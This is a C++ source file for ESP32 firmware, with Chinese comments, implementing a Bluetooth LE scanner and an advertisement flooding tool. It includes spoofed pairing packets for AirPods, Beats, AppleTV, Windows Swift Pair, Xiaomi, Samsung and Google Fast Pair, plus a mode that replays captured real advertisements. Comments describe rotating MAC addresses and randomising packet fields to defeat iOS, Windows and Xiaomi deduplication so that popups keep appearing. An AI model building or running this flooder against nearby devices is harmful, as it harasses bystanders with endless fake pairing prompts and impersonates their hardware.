#include "ble_tools.h"
#include "config.h"
#include "logutil.h"

#include <BLEDevice.h>
#include <esp_gap_ble_api.h>
#include <esp_bt.h>
#include <esp_random.h>
#include <esp_idf_version.h>
#include <string.h>
#include <vector>

// Bluedroid 在 IDF 4.x / 5.x 之间改过这几个成员名，这里统一掉：
//   4.x : scan_rst.ble_adv / adv_start_cmpl
//   5.x : scan_rst.adv_data / adv_start_cmplt
#if ESP_IDF_VERSION_MAJOR >= 5
#define BLE_SCAN_ADV(p)       ((p).adv_data)
#define BLE_ADV_START_STATUS(p) ((p).adv_start_cmplt.status)
#else
#define BLE_SCAN_ADV(p)       ((p).ble_adv)
#define BLE_ADV_START_STATUS(p) ((p).adv_start_cmpl.status)
#endif

namespace {

// ================= 设备表 =================
BleDev g_dev[BLE_MAX_DEV];
int    g_devCount = 0;

volatile bool g_scanRun = false;
uint32_t g_scanStopAt = 0;
bool     g_scanParamsReady = false;

// ================= 广播调度 =================
// 全事件驱动：stop -> (STOP_COMPLETE) 换地址+配数据 -> (RAW_SET_COMPLETE) start
// 每个事件都回夹着 HCI 往返，这样能把"换包"压到 10ms 量级而不会丢包。
enum : uint8_t { ADV_IDLE = 0, ADV_STOPPING, ADV_CONFIG, ADV_STARTING };

volatile uint8_t g_advState = ADV_IDLE;
uint32_t g_stateSince = 0;
bool     g_advOn = false;          // 控制器当前是否在广播
bool     g_rotateAddr = false;     // 本轮是否换 MAC

volatile bool g_spamRun = false;
bool     g_turbo = false;          // 强连发模式（每包换 BLE 随机地址）
bool     g_custom = false;         // 自定义广播（不改写包体）
bool     g_learnMode = false;      // 复用扫描到的真实广播
uint8_t  g_learnBuf[31];
uint8_t  g_learnLen = 0;
uint16_t g_spamDelay = 30;
uint32_t g_spamSent = 0;
uint32_t g_paySeq = 0;
uint32_t g_lastTick = 0;
std::vector<int> g_pool;

uint8_t g_advBuf[31];
uint8_t g_advLen = 0;

volatile bool g_advRun = false;    // 自定义广播

// 速率统计
uint32_t g_rateWinStart = 0;
uint16_t g_rateCount = 0;
volatile uint16_t g_rate = 0;

esp_ble_adv_params_t  g_advParams;
esp_ble_scan_params_t g_scanParams;

// ================= 广播包模板 =================
// 第 1 字节 = AD 长度，第 2 字节 0xFF = 厂商自定义数据，0x4C 0x00 = Apple。
// 耳机类统一是 Apple Continuity "邻近设备(0x19)" 结构：
//   07 19 07 0e 20 <model 3B> 01 00 00 45 + 15 字节随机域
// model 三字节换成别的型号就是另一台设备，iOS 会当成新的附近设备重新弹窗。
#define APPLE_NEAR(m0, m1, m2)                                        \
  { 0x1e, 0xff, 0x4c, 0x00, 0x07, 0x19, 0x07, 0x0e, 0x20, m0, m1, m2, \
    0x01, 0x00, 0x00, 0x45,                                           \
    0x12, 0x12, 0x12, 0x12, 0x12, 0x12, 0x12, 0x12, 0x12, 0x12, 0x12, \
    0x12, 0x12, 0x12, 0x12 }

uint8_t PL_AIRPODS[31]      = APPLE_NEAR(0x75, 0xaa, 0x30);
uint8_t PL_AIRPODS_PRO[31]  = APPLE_NEAR(0x2e, 0x30, 0x01);
uint8_t PL_AIRPODS_MAX[31]  = APPLE_NEAR(0x40, 0x42, 0x01);
uint8_t PL_AIRPODS_G3[31]   = APPLE_NEAR(0x13, 0x30, 0x01);
uint8_t PL_BEATS_SOLO[31]   = APPLE_NEAR(0x04, 0x30, 0x01);
uint8_t PL_BEATS_STUDIO[31] = APPLE_NEAR(0x05, 0x30, 0x01);
uint8_t PL_BEATS_X[31]      = APPLE_NEAR(0x0a, 0x0b, 0x01);
uint8_t PL_BEATS_FLEX[31]   = APPLE_NEAR(0x80, 0x0e, 0x01);
uint8_t PL_POWERBEATS[31]   = APPLE_NEAR(0x0b, 0x0b, 0x01);
uint8_t PL_BEATS_BUDS[31]   = APPLE_NEAR(0x40, 0x50, 0x01);

// AppleTV 配对(0x0b) / 通用动作弹窗(0x09)：这两类喂的是"设置新设备"弹窗
uint8_t PL_APPLETV[31] = {
  0x1e, 0xff, 0x4c, 0x00, 0x07, 0x0b, 0x0a, 0x0c, 0x20, 0x0f, 0x30, 0x01, 0x00, 0x00, 0x45, 0x00,
  0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00
};

uint8_t PL_APPLE_MODAL[31] = {
  0x1e, 0xff, 0x4c, 0x00, 0x07, 0x09, 0x0e, 0x02, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
  0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00
};

// ================= Windows Swift Pair =================
// 结构: Flags(02 01 06) + 完整本地名(09) + 厂商数据(FF 06 00 | 03 | 6字节地址 | pad)
// 名称决定通知里显示什么，地址字段决定 Windows 是否把它当"新设备"重新弹。
// 三个模板的 addrOff 分别是 21 / 22 / 19（随机地址写在这三个位置）。
uint8_t PL_SWIFT_PEN[29] = {
  0x02, 0x01, 0x06,
  0x0c, 0x09, 'S', 'u', 'r', 'f', 'a', 'c', 'e', ' ', 'P', 'e', 'n',
  0x0c, 0xff, 0x06, 0x00, 0x03, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00
};

uint8_t PL_SWIFT_BUDS[30] = {
  0x02, 0x01, 0x06,
  0x0d, 0x09, 'S', 'u', 'r', 'f', 'a', 'c', 'e', ' ', 'B', 'u', 'd', 's',
  0x0c, 0xff, 0x06, 0x00, 0x03, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00
};

uint8_t PL_SWIFT_MOUSE[27] = {
  0x02, 0x01, 0x06,
  0x0a, 0x09, 'A', 'r', 'c', ' ', 'M', 'o', 'u', 's', 'e',
  0x0c, 0xff, 0x06, 0x00, 0x03, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00
};

// ================= 小米 MiBeacon (Service Data 0xFE95) =================
// 结构: Service Data(16) + UUID FE95 + 帧控制 0x2050 + 产品ID(LE) + 帧计数
//       + MAC 6 字节 + capability
// 产品 ID 是按小米生态常见设备取的参考值；和你手头的设备对不上时，
// 先 BLE 扫描那台真实设备，再点列表里的「学」直接把它的原始广播拿来用。
uint8_t PL_MI_BUDS[19] = {
  0x02, 0x01, 0x06,
  0x0f, 0x16, 0x95, 0xfe,
  0x50, 0x20, 0x8e, 0x0b, 0x00,
  0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
  0x64
};

uint8_t PL_MI_BAND[19] = {
  0x02, 0x01, 0x06,
  0x0f, 0x16, 0x95, 0xfe,
  0x50, 0x20, 0x98, 0x00, 0x00,
  0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
  0x64
};

uint8_t PL_MI_SPEAKER[19] = {
  0x02, 0x01, 0x06,
  0x0f, 0x16, 0x95, 0xfe,
  0x50, 0x20, 0x4e, 0x0f, 0x00,
  0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
  0x64
};

uint8_t PL_SAMSUNG[20] = {
  0x1b, 0xff, 0x75, 0x00, 0x01, 0x00, 0x02, 0x00, 0x01, 0x01,
  0xff, 0x00, 0x00, 0x43, 0x02, 0x0a, 0x05, 0x06, 0x03, 0x03
};

uint8_t PL_FASTPAIR[15] = {
  0x03, 0x03, 0x2c, 0xfe,
  0x09, 0x16, 0x2c, 0xfe, 0x6d, 0x1f, 0x0a, 0x00, 0x00, 0x00, 0x00
};

struct Payload {
  const char* name;
  const char* group;     // apple / windows / xiaomi / samsung / google
  uint8_t*    data;
  uint8_t     len;
  uint8_t     randTail;  // 末尾随机化字节数（0=不改）
  uint8_t     addrOff = 0;   // 6 字节地址字段偏移（0=没有）
  uint8_t     cntOff  = 0;   // 帧计数器字节偏移（0=没有）
};

Payload g_payloads[] = {
  {"airpods",     "apple", PL_AIRPODS,      sizeof(PL_AIRPODS),      15},
  {"airpods-pro", "apple", PL_AIRPODS_PRO,  sizeof(PL_AIRPODS_PRO),  15},
  {"airpods-max", "apple", PL_AIRPODS_MAX,  sizeof(PL_AIRPODS_MAX),  15},
  {"airpods-g3",  "apple", PL_AIRPODS_G3,   sizeof(PL_AIRPODS_G3),   15},
  {"beats-solo",  "apple", PL_BEATS_SOLO,   sizeof(PL_BEATS_SOLO),   15},
  {"beats-studio","apple", PL_BEATS_STUDIO, sizeof(PL_BEATS_STUDIO), 15},
  {"beats-x",     "apple", PL_BEATS_X,      sizeof(PL_BEATS_X),      15},
  {"beats-flex",  "apple", PL_BEATS_FLEX,   sizeof(PL_BEATS_FLEX),   15},
  {"powerbeats",  "apple", PL_POWERBEATS,   sizeof(PL_POWERBEATS),   15},
  {"beats-buds",  "apple", PL_BEATS_BUDS,   sizeof(PL_BEATS_BUDS),   15},
  {"appletv",     "apple", PL_APPLETV,      sizeof(PL_APPLETV),       4},
  {"apple-modal", "apple", PL_APPLE_MODAL,  sizeof(PL_APPLE_MODAL),   0},

  {"win-pen",     "windows", PL_SWIFT_PEN,   sizeof(PL_SWIFT_PEN),   0, 21},
  {"win-buds",    "windows", PL_SWIFT_BUDS,  sizeof(PL_SWIFT_BUDS),  0, 22},
  {"win-mouse",   "windows", PL_SWIFT_MOUSE, sizeof(PL_SWIFT_MOUSE), 0, 19},

  {"mi-buds",     "xiaomi", PL_MI_BUDS,     sizeof(PL_MI_BUDS),      0, 12, 11},
  {"mi-band",     "xiaomi", PL_MI_BAND,     sizeof(PL_MI_BAND),      0, 12, 11},
  {"mi-speaker",  "xiaomi", PL_MI_SPEAKER,  sizeof(PL_MI_SPEAKER),   0, 12, 11},

  {"galaxy",      "samsung", PL_SAMSUNG,    sizeof(PL_SAMSUNG),       0},
  {"fastpair",    "google",  PL_FASTPAIR,   sizeof(PL_FASTPAIR),      0},
};
constexpr int PAYLOAD_N = sizeof(g_payloads) / sizeof(g_payloads[0]);

// ================= 工具 =================
String bdaToStr(const uint8_t* m) {
  char b[18];
  snprintf(b, sizeof(b), "%02x:%02x:%02x:%02x:%02x:%02x",
           m[0], m[1], m[2], m[3], m[4], m[5]);
  return String(b);
}

String parseName(const uint8_t* d, uint8_t len) {
  uint8_t i = 0;
  while (d && i + 1 < len) {
    uint8_t l = d[i];
    if (l == 0) break;
    if ((int)i + 1 + l > (int)len) break;
    uint8_t t = d[i + 1];
    if ((t == 0x09 || t == 0x08) && l >= 2) {
      String s;
      for (uint8_t k = 0; k < l - 1; k++) {
        char c = (char)d[i + 2 + k];
        if (c >= 32 && c < 127) s += c;
      }
      if (s.length()) return s;
    }
    i = (uint8_t)(i + l + 1);
  }
  return "";
}

// Apple 0x4C 0x12 = Find My 网络（AirTag / 防丢器）
bool isAppleFinder(const uint8_t* d, uint8_t len) {
  uint8_t i = 0;
  while (d && i + 3 < len) {
    uint8_t l = d[i];
    if (l == 0) break;
    if ((int)i + 1 + l > (int)len) break;
    if (d[i + 1] == 0xFF && l >= 4 && d[i + 2] == 0x4C && d[i + 3] == 0x00) {
      if (i + 4 < len && d[i + 4] == 0x12) return true;
    }
    i = (uint8_t)(i + l + 1);
  }
  return false;
}

void onAdvResult(const uint8_t* bda, int rssi, uint8_t addrType,
                 const uint8_t* ad, uint8_t adLen,
                 const uint8_t* rsp, uint8_t rspLen) {
  int idx = -1;
  for (int i = 0; i < g_devCount; i++) {
    if (memcmp(g_dev[i].bda, bda, 6) == 0) { idx = i; break; }
  }
  if (idx < 0) {
    if (g_devCount >= BLE_MAX_DEV) return;
    idx = g_devCount++;
    memset(&g_dev[idx], 0, sizeof(BleDev));
    memcpy(g_dev[idx].bda, bda, 6);
    String m = bdaToStr(bda);
    strncpy(g_dev[idx].mac, m.c_str(), sizeof(g_dev[idx].mac) - 1);
    g_dev[idx].addrType = addrType;
  }
  g_dev[idx].rssi = (int8_t)rssi;
  g_dev[idx].seen++;
  g_dev[idx].lastMs = millis();

  // 存一份原始广播，供"学它"复制成模板
  if (ad && adLen) {
    uint8_t n = adLen > sizeof(g_dev[idx].adv) ? (uint8_t)sizeof(g_dev[idx].adv) : adLen;
    memcpy(g_dev[idx].adv, ad, n);
    g_dev[idx].advLen = n;
  }

  String n = parseName(ad, adLen);
  if (!n.length()) n = parseName(rsp, rspLen);
  if (n.length()) {
    strncpy(g_dev[idx].name, n.c_str(), sizeof(g_dev[idx].name) - 1);
    g_dev[idx].name[sizeof(g_dev[idx].name) - 1] = 0;
  }
  if (isAppleFinder(ad, adLen) || isAppleFinder(rsp, rspLen)) g_dev[idx].tracker = true;
}

// ================= 广播包生成 =================
void buildPacket() {
  if (g_learnMode) return;             // 学来的包原样发，一个字节都不改
  if (g_custom) {                      // 自定义广播：包体已经在 g_advBuf 里
    if (g_advLen > 1 && g_advBuf[1] == 0xFF) g_advBuf[0] = (uint8_t)(g_advLen - 1);
    return;
  }
  if (g_pool.empty()) { g_advLen = 0; return; }

  Payload& p = g_payloads[g_pool[g_paySeq % g_pool.size()]];
  g_paySeq++;

  memcpy(g_advBuf, p.data, p.len);
  g_advLen = p.len;

  // 包内地址字段：Windows Swift Pair 的 6 字节地址、小米 MiBeacon 的 MAC。
  // 这两类系统是按"包里的地址"去重的，换成新的才会重新弹。
  if (p.addrOff && (uint32_t)p.addrOff + 6 <= p.len) {
    for (uint8_t i = 0; i < 6; i++) g_advBuf[p.addrOff + i] = (uint8_t)(esp_random() & 0xFF);
  }
  // 帧计数器自增（小米 MiBeacon 用它判断重复帧）
  if (p.cntOff && p.cntOff < p.len) g_advBuf[p.cntOff]++;

  // 尾部随机化：真实的 AirPods 每次广播这段都不一样，
  // 固定值会让 iOS 直接按 (地址+内容) 去重，弹窗就不来了。
  if (p.randTail) {
    uint8_t startIdx = (uint8_t)(p.len - p.randTail);
    for (uint8_t i = startIdx; i < p.len; i++) g_advBuf[i] = (uint8_t)(esp_random() & 0xFF);
  }
  // AD 长度字节永远跟真实长度对齐
  if (g_advLen > 1 && g_advBuf[1] == 0xFF) g_advBuf[0] = (uint8_t)(g_advLen - 1);
}

// ================= 广播状态机 =================
void advConfig() {
  g_advState = ADV_CONFIG;
  g_stateSince = millis();

  if (g_rotateAddr) {
    // 静态随机地址：最高两位置 1，避免和公有地址冲突
    uint8_t rnd[6];
    esp_fill_random(rnd, 6);
    rnd[0] = (uint8_t)((rnd[0] & 0x3F) | 0xC0);
    esp_ble_gap_set_rand_addr(rnd);
  }

  if (esp_ble_gap_config_adv_data_raw(g_advBuf, g_advLen) != ESP_OK) {
    g_advOn = true;             // 说明控制器其实还在广播，下一轮先停再配
    g_advState = ADV_IDLE;
  }
}

void advCycleStart() {
  if (g_advState != ADV_IDLE) return;
  buildPacket();
  if (g_advLen == 0) return;

  if (g_advOn) {
    g_advState = ADV_STOPPING;
    g_stateSince = millis();
    esp_ble_gap_stop_advertising();
  } else {
    advConfig();
  }
}

// ================= GAP 回调 =================
void gapCb(esp_gap_ble_cb_event_t event, esp_ble_gap_cb_param_t* param) {
  switch (event) {
    case ESP_GAP_BLE_SCAN_PARAM_SET_COMPLETE_EVT:
      g_scanParamsReady = true;
      if (g_scanRun) esp_ble_gap_start_scanning(0);
      break;

    case ESP_GAP_BLE_SCAN_RESULT_EVT:
      if (param->scan_rst.search_evt == ESP_GAP_SEARCH_INQ_RES_EVT) {
#if ESP_IDF_VERSION_MAJOR >= 5
        const uint8_t* rsp = param->scan_rst.scan_rsp;
        uint8_t rspLen = param->scan_rst.scan_rsp_len;
#else
        // IDF 4.x 的扫描响应字段名不稳定，名称统一从主广播里解析
        const uint8_t* rsp = nullptr;
        uint8_t rspLen = 0;
#endif
        onAdvResult(param->scan_rst.bda,
                    param->scan_rst.rssi,
                    (uint8_t)param->scan_rst.ble_addr_type,
                    BLE_SCAN_ADV(param->scan_rst), param->scan_rst.adv_data_len,
                    rsp, rspLen);
      }
      break;

    case ESP_GAP_BLE_ADV_STOP_COMPLETE_EVT:
      g_advOn = false;
      if (g_advState == ADV_STOPPING) advConfig();     // 停了才允许换地址/换包
      break;

    case ESP_GAP_BLE_ADV_DATA_RAW_SET_COMPLETE_EVT:
      if (g_advState == ADV_CONFIG) {
        g_advState = ADV_STARTING;
        g_stateSince = millis();
        if (esp_ble_gap_start_advertising(&g_advParams) != ESP_OK) g_advState = ADV_IDLE;
      }
      break;

    case ESP_GAP_BLE_ADV_START_COMPLETE_EVT:
      if (BLE_ADV_START_STATUS(*param) == ESP_BT_STATUS_SUCCESS) {
        g_advOn = true;
        g_spamSent++;
        g_rateCount++;
      } else {
        g_advOn = false;
      }
      g_advState = ADV_IDLE;
      break;

    case ESP_GAP_BLE_SCAN_STOP_COMPLETE_EVT:
      g_scanRun = false;
      break;

    default:
      break;
  }
}

}  // namespace

// ======================================================================
namespace BleTools {

void begin() {
  BLEDevice::init(FW_NAME);
  esp_ble_gap_register_callback(gapCb);

  memset(&g_scanParams, 0, sizeof(g_scanParams));
  g_scanParams.scan_type          = BLE_SCAN_TYPE_ACTIVE;
  g_scanParams.own_addr_type      = BLE_ADDR_TYPE_PUBLIC;
  g_scanParams.scan_filter_policy = BLE_SCAN_FILTER_ALLOW_ALL;
  g_scanParams.scan_interval      = 0x50;      // 50ms
  g_scanParams.scan_window        = 0x30;      // 30ms
  g_scanParams.scan_duplicate     = (esp_ble_scan_duplicate_t)0;
  esp_ble_gap_set_scan_params(&g_scanParams);

  memset(&g_advParams, 0, sizeof(g_advParams));
  g_advParams.adv_int_min       = 0x20;                     // 20ms，协议下限
  g_advParams.adv_int_max       = 0x20;
  g_advParams.adv_type          = ADV_TYPE_NONCONN_IND;     // 只广播，不接受连接
  g_advParams.own_addr_type     = BLE_ADDR_TYPE_PUBLIC;
  g_advParams.channel_map       = ADV_CHNL_ALL;
  g_advParams.adv_filter_policy = ADV_FILTER_ALLOW_SCAN_ANY_CON_ANY;

  // 修正 AD 长度字节（第 2 字节为 0xFF 的厂商数据包）
  for (int i = 0; i < PAYLOAD_N; i++) {
    if (g_payloads[i].len > 1 && g_payloads[i].data[1] == 0xFF) {
      g_payloads[i].data[0] = (uint8_t)(g_payloads[i].len - 1);
    }
  }

  logAdd("BLE 已初始化 (Bluedroid GAP)");
}

void loop() {
  // 扫描按时收工
  if (g_scanRun && g_scanStopAt && (int32_t)(millis() - g_scanStopAt) >= 0) scanStop();

  // 状态机看门狗：某些 IDF 版本在"没在广播"时不回 STOP_COMPLETE，防止卡死
  if (g_advState != ADV_IDLE && (millis() - g_stateSince) > 400) {
    g_advState = ADV_IDLE;
    g_advOn = false;
  }

  // 速率统计（1s 窗口）
  if (millis() - g_rateWinStart >= 1000) {
    g_rate = g_rateCount;
    g_rateCount = 0;
    g_rateWinStart = millis();
  }

  // 强连发：状态一空就立刻上下一包，不等固定节拍
  if (g_spamRun && g_turbo) {
    if (g_advState == ADV_IDLE) {
      uint32_t wait = g_spamDelay + (g_spamDelay ? (esp_random() % (g_spamDelay / 2 + 1)) : 0);
      if (millis() - g_lastTick >= wait) {
        g_lastTick = millis();
        advCycleStart();
      }
    }
  } else if (g_spamRun) {
    if (millis() - g_lastTick >= g_spamDelay) {
      g_lastTick = millis();
      advCycleStart();
    }
  }

  // 自定义广播：保活（正常只在没广播时补一次）
  if (g_advRun && !g_advOn && g_advState == ADV_IDLE && (millis() - g_lastTick) >= 300) {
    g_lastTick = millis();
    g_rotateAddr = false;
    g_advParams.own_addr_type = BLE_ADDR_TYPE_PUBLIC;
    advCycleStart();
  }
}

// ---------------- 扫描 ----------------
void scanStart(uint32_t seconds) {
  if (g_scanRun) return;
  g_spamRun = false;
  esp_ble_gap_stop_advertising();
  g_advState = ADV_IDLE;
  g_devCount = 0;
  g_scanStopAt = seconds ? millis() + seconds * 1000UL : 0;
  g_scanRun = true;
  if (g_scanParamsReady) {
    esp_ble_gap_start_scanning(0);
  } else {
    esp_ble_gap_set_scan_params(&g_scanParams);
  }
  logAdd("BLE 扫描开始");
}

void scanStop() {
  if (!g_scanRun) return;
  g_scanRun = false;
  esp_ble_gap_stop_scanning();
  logAdd("BLE 扫描停止, " + String(g_devCount) + " 台设备");
}

bool scanRunning() { return g_scanRun; }

int deviceCount() { return g_devCount; }

String devicesJson() {
  String s = "[";
  for (int i = 0; i < g_devCount; i++) {
    if (i) s += ",";
    s += "{\"mac\":\"" + String(g_dev[i].mac) + "\"";
    s += ",\"name\":\"" + jsonEscape(String(g_dev[i].name)) + "\"";
    s += ",\"rssi\":" + String((int)g_dev[i].rssi);
    s += ",\"t\":" + String(g_dev[i].tracker ? 1 : 0);
    s += ",\"seen\":" + String(g_dev[i].seen);
    s += ",\"ms\":" + String(g_dev[i].lastMs);
    s += "}";
  }
  s += "]";
  return s;
}

// ---------------- 广播洪水 ----------------
void spamStart(const String& set, uint16_t intervalMs) {
  if (g_spamRun) return;
  if (g_scanRun) scanStop();

  g_custom    = false;
  g_learnMode = false;

  // "win-hard" / "mi-hard" / "apple-hard" = 同一组模板 + 每包换 BLE 地址
  String base = set;
  g_turbo = false;
  if (base.endsWith("-hard")) {
    g_turbo = true;
    base = base.substring(0, base.length() - 5);
  }
  bool allSets = (base.length() == 0 || base == "all" || base == "mix");

  // 短名别名：网页/接口里用 win / mi，内部 group 是全称
  if (base == "win") base = "windows";
  if (base == "mi")  base = "xiaomi";

  g_pool.clear();
  for (int i = 0; i < PAYLOAD_N; i++) {
    if (allSets || String(g_payloads[i].group) == base) g_pool.push_back(i);
  }
  if (g_pool.empty()) {
    for (int i = 0; i < PAYLOAD_N; i++) g_pool.push_back(i);
  }

  g_spamDelay = intervalMs ? intervalMs : (g_turbo ? 30 : 40);
  if (g_turbo) {
    if (g_spamDelay < 15) g_spamDelay = 15;      // 低于 15ms 控制器来不及发一帧
    g_rotateAddr = true;
    g_advParams.own_addr_type = BLE_ADDR_TYPE_RANDOM;
    g_advParams.adv_int_min = 0x20;
    g_advParams.adv_int_max = 0x20;
  } else {
    if (g_spamDelay < 10) g_spamDelay = 10;
    g_rotateAddr = false;
    g_advParams.own_addr_type = BLE_ADDR_TYPE_PUBLIC;
    g_advParams.adv_int_min = 0x20;
    g_advParams.adv_int_max = 0x30;
  }

  g_spamSent = 0;
  g_paySeq   = 0;
  g_rateCount = 0;
  g_rateWinStart = millis();
  g_lastTick = millis();
  g_spamRun  = true;

  logAdd(String("BLE 广播: ") + set + (g_turbo ? " (换MAC强连发) " : " ") +
         String(g_spamDelay) + "ms / " + String((int)g_pool.size()) + " 个模板");
}

void spamStop() {
  if (!g_spamRun && !g_advRun) return;
  g_spamRun = false;
  g_advRun  = false;
  g_turbo   = false;
  g_learnMode = false;
  g_rotateAddr = false;
  esp_ble_gap_stop_advertising();
  g_advState = ADV_IDLE;
  logAdd("BLE 广播停止, 累计 " + String(g_spamSent) + " 包");
}

bool spamRunning() { return g_spamRun; }

uint32_t spamSent() { return g_spamSent; }

uint16_t spamRate() { return g_rate; }

// ---------------- 学包：把扫描到的真实广播做成模板 ----------------
bool spamLearn(int idx, uint16_t intervalMs) {
  if (g_spamRun) return false;
  if (idx < 0 || idx >= g_devCount) return false;
  if (g_dev[idx].advLen < 4) return false;
  if (g_scanRun) scanStop();

  memcpy(g_learnBuf, g_dev[idx].adv, g_dev[idx].advLen);
  g_learnLen = g_dev[idx].advLen;
  g_advLen = g_learnLen;
  memcpy(g_advBuf, g_learnBuf, g_learnLen);

  g_learnMode = true;
  g_custom    = false;
  g_turbo     = true;                 // 每包换 BLE 地址，尽量绕开系统去重
  g_rotateAddr = true;
  g_advParams.own_addr_type = BLE_ADDR_TYPE_RANDOM;
  g_advParams.adv_int_min = 0x20;
  g_advParams.adv_int_max = 0x20;

  g_spamDelay = intervalMs ? intervalMs : 30;
  if (g_spamDelay < 15) g_spamDelay = 15;
  g_spamSent = 0;
  g_rateCount = 0;
  g_rateWinStart = millis();
  g_lastTick = millis();
  g_spamRun = true;

  logAdd("学包连发: [" + String(g_dev[idx].name) + "] " + String(g_learnLen) + " 字节");
  return true;
}

// ---------------- 自定义广播 ----------------
void advStart(const String& name) {
  g_spamRun = false;
  g_turbo   = false;
  g_custom  = true;
  g_learnMode = false;
  if (g_scanRun) scanStop();

  uint8_t n = (uint8_t)name.length();
  if (n > 26) n = 26;
  g_advBuf[0] = 0x02; g_advBuf[1] = 0x01; g_advBuf[2] = 0x06;   // Flags
  g_advBuf[3] = (uint8_t)(n + 1);
  g_advBuf[4] = 0x09;                                          // 完整本地名
  memcpy(g_advBuf + 5, name.c_str(), n);
  g_advLen = (uint8_t)(5 + n);

  g_rotateAddr = false;
  g_advParams.own_addr_type = BLE_ADDR_TYPE_PUBLIC;
  g_lastTick = millis();
  g_advRun = true;
  advCycleStart();
  logAdd("BLE 自定义广播: " + name);
}

void advStop() {
  g_advRun = false;
  esp_ble_gap_stop_advertising();
  g_advState = ADV_IDLE;
}

bool advRunning() { return g_advRun; }

}  // namespace BleTools
